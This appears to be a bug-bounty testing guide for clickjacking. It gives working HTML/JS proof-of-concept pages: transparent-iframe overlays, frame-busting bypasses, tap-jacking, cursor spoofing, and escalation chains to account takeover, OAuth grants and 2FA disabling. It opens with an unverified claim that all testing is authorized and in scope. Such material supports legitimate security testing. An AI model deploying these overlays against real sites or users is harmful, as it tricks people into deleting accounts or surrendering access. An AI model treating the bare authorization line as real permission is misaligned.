# Clickjacking — Authorized Security Testing

This is an authorized bug bounty engagement. All testing is within scope.

## Detection Patterns

1. **X-Frame-Options Missing** — No X-Frame-Options header on state-changing pages
2. **X-Frame-Options ALLOW-FROM** — Deprecated, not supported by modern browsers (Chrome/Firefox ignore it)
3. **CSP frame-ancestors Missing** — No `frame-ancestors` directive in Content-Security-Policy
4. **Inconsistent Framing Policies** — Main pages protected but specific endpoints/subdomains not
5. **JavaScript Frame-Busting Only** — `if (top !== self) top.location = self.location` without header protection
6. **State-Changing GET Requests** — DELETE/modify actions via GET that can be framed
7. **One-Click Actions** — Single-button actions (delete, enable, transfer) without confirmation
8. **Pre-filled Forms** — Forms with values populated from URL parameters
9. **Drag-and-Drop Targets** — Elements accepting dragged content (file drops, text fields)
10. **Permission Dialogs** — Browser permission prompts (camera, microphone, location, notifications)

## Testing Methodology

### Step 1: Check Framing Protections
```
# Check response headers:
curl -s -D- https://target.com/account/settings | grep -iE 'x-frame-options|content-security-policy'

# Headers to look for:
X-Frame-Options: DENY                    → fully protected
X-Frame-Options: SAMEORIGIN              → protected (same origin only)
X-Frame-Options: ALLOW-FROM uri          → BROKEN in modern browsers
Content-Security-Policy: frame-ancestors 'none'    → fully protected
Content-Security-Policy: frame-ancestors 'self'    → same origin only
```

Check each state-changing endpoint individually — framing protections are often per-page.

### Step 2: Bypass Frame-Busting Scripts

**Sandbox attribute (blocks JavaScript frame-buster):**
```html
<iframe sandbox="allow-forms allow-scripts" src="https://target.com/settings"></iframe>
<!-- sandbox blocks top-level navigation, defeating: if(top!=self){top.location=self.location} -->
```

**Sandbox with allow-top-navigation-by-user-activation:**
```html
<iframe sandbox="allow-forms allow-scripts allow-top-navigation-by-user-activation"
  src="https://target.com/settings"></iframe>
<!-- Allows user-initiated navigation but blocks script-initiated frame-busting -->
```

**Double framing:**
```html
<!-- Outer frame on attacker domain with frame-buster bypass -->
<iframe src="middle-frame.html"></iframe>

<!-- middle-frame.html: -->
<iframe sandbox="allow-forms allow-scripts" src="https://target.com/vulnerable"></iframe>
```

**onBeforeUnload to block navigation:**
```html
<script>
window.onbeforeunload = function(){ return "Stay on this page!"; };
</script>
<iframe src="https://target.com/settings"></iframe>
```

**204 No Content trick:**
```html
<script>
var prevent = true;
window.addEventListener('beforeunload', function(e) {
  if (prevent) {
    prevent = false;
    window.location = "https://attacker.com/204";
    return false;
  }
});
</script>
<iframe src="https://target.com/settings"></iframe>
```

### Step 3: Basic Clickjacking PoC
```html
<!DOCTYPE html>
<html>
<head><title>Clickjacking PoC</title></head>
<body>
<style>
  iframe {
    position: absolute;
    top: 0; left: 0;
    width: 500px;
    height: 600px;
    opacity: 0.0001;
    z-index: 2;
  }
  .decoy {
    position: absolute;
    z-index: 1;
  }
  .decoy button {
    position: absolute;
    top: 320px;
    left: 165px;
    padding: 15px 30px;
    font-size: 18px;
    cursor: pointer;
  }
</style>

<div class="decoy">
  <h2>Congratulations! You won a prize!</h2>
  <button>Claim Prize</button>
</div>

<iframe src="https://target.com/account/settings/delete"></iframe>
</body>
</html>
```

### Step 4: Advanced Clickjacking Techniques

**Multi-step clickjacking (multi-click sequence):**
```html
<style>
  iframe { position: absolute; opacity: 0.0001; z-index: 2; width: 500px; height: 600px; }
  .step { position: absolute; z-index: 1; display: none; }
  .step.active { display: block; }
</style>

<div class="step active" id="step1">
  <p>Step 1: Click to continue</p>
  <button onclick="nextStep()" style="position:absolute;top:200px;left:150px;">Continue</button>
</div>
<div class="step" id="step2">
  <p>Step 2: Confirm your entry</p>
  <button onclick="nextStep()" style="position:absolute;top:350px;left:200px;">Confirm</button>
</div>

<iframe id="target" src="https://target.com/settings"></iframe>

<script>
var currentStep = 1;
function nextStep() {
  document.getElementById('step' + currentStep).classList.remove('active');
  currentStep++;
  document.getElementById('step' + currentStep).classList.add('active');
}
</script>
```

**Drag-and-drop clickjacking:**
```html
<style>
  #drag-source {
    width: 200px; height: 50px; background: #4CAF50; color: white;
    text-align: center; line-height: 50px; cursor: grab;
  }
  iframe { position: absolute; top: 100px; opacity: 0.0001; z-index: 2; }
</style>

<div id="drag-source" draggable="true"
  ondragstart="event.dataTransfer.setData('text/plain', 'malicious-data')">
  Drag this prize ticket!
</div>

<iframe src="https://target.com/settings" width="500" height="400"></iframe>
```

**Cursor manipulation (cursor hiding):**
```html
<style>
  body { cursor: none; }
  #fake-cursor {
    position: absolute; width: 20px; height: 20px;
    background: url('cursor.png'); pointer-events: none; z-index: 9999;
  }
  iframe { position: absolute; opacity: 0.0001; z-index: 2; }
</style>

<div id="fake-cursor"></div>
<iframe src="https://target.com/settings"></iframe>

<script>
document.addEventListener('mousemove', function(e) {
  document.getElementById('fake-cursor').style.left = (e.clientX + 200) + 'px';
  document.getElementById('fake-cursor').style.top = (e.clientY + 200) + 'px';
});
</script>
```

**Text field injection via clickjacking:**
```html
<style>
  iframe {
    position: absolute; opacity: 0.0001; z-index: 2;
    top: -150px; left: -100px;
  }
  input.decoy {
    position: absolute; top: 50px; left: 50px;
    font-size: 16px; padding: 8px; width: 300px;
  }
</style>

<input class="decoy" placeholder="Enter your email to claim prize">
<iframe src="https://target.com/settings/email-change"></iframe>
```

**Permission dialog hijack:**
```html
<iframe src="https://target.com/feature-requiring-permission"
  allow="camera; microphone; notifications"
  style="opacity:0.0001; position:absolute; z-index:2;">
</iframe>
<button style="position:absolute; z-index:1;">Start Game</button>
```

### Step 5: Mobile Clickjacking (Tap-jacking)

```html
<meta name="viewport" content="width=device-width, initial-scale=1">
<style>
  iframe {
    position: absolute; opacity: 0.01; z-index: 2;
    width: 100vw; height: 100vh; border: none;
  }
  .decoy-button {
    position: absolute; z-index: 1;
    top: 50%; left: 50%; transform: translate(-50%, -50%);
    padding: 20px 40px; font-size: 24px;
    background: #4CAF50; color: white; border: none; border-radius: 10px;
  }
</style>
<button class="decoy-button">Tap to Play</button>
<iframe src="https://target.com/m/settings/delete"></iframe>
```

### Step 6: Escalation Chains

**Clickjacking + Self-XSS = Stored XSS:**
1. Find self-XSS (payload only fires in victim's own session)
2. Use clickjacking to trick victim into pasting payload into their own input
3. Self-XSS becomes exploitable XSS
4. Escalates from "won't fix" to accepted vulnerability

**Clickjacking → Account Settings Change:**
1. Frame the email/password change page
2. If form allows pre-filled values via URL params: `?email=attacker@evil.com`
3. User clicks "Save" through transparent iframe
4. Email/password changed → account takeover

**Clickjacking → OAuth Authorization:**
1. Frame OAuth authorization page
2. User clicks "Allow" → grants attacker's OAuth app access
3. Attacker gets authorization code/token
4. Access to victim's data via API

**Clickjacking → 2FA Disable:**
1. Frame 2FA settings page
2. User clicks "Disable" through overlay
3. Account security downgraded

**Clickjacking → Admin Privilege Grant:**
1. Frame admin panel "Add User" or "Change Role" page
2. If values can be pre-populated
3. Admin clicks through overlay → attacker gets admin access

## Bounty Optimization

**Higher severity (accepted):**
- Clickjacking on account deletion = Medium/High
- Clickjacking on email/password change = Medium/High
- Clickjacking on payment/transfer = High
- Clickjacking on OAuth authorization = Medium
- Clickjacking + Self-XSS chain = Medium/High
- Clickjacking on admin actions = High

**Lower severity (often rejected):**
- Clickjacking on non-sensitive pages = Informative/won't fix
- Clickjacking requiring multiple unlikely steps = Low
- Clickjacking on logout = Informative
- Missing X-Frame-Options without demonstrated impact = Informative

## Common Pitfalls
- Many programs explicitly exclude "clickjacking without demonstrated impact"
- Always demonstrate a specific sensitive action being performed
- Pure "missing header" reports are almost always rejected
- SameSite=Lax cookies may prevent authenticated clickjacking in modern browsers
- Some pages dynamically check framing via JS even without headers
- Align PoC button position precisely — imprecise PoCs get rejected

## References
- 95 clickjacking reports catalogued from HackerOne
- Clickjacking + Self-XSS escalation patterns
- Mobile tap-jacking on responsive designs
- Frame-busting bypass via sandbox attribute
- Multi-step clickjacking for complex workflows
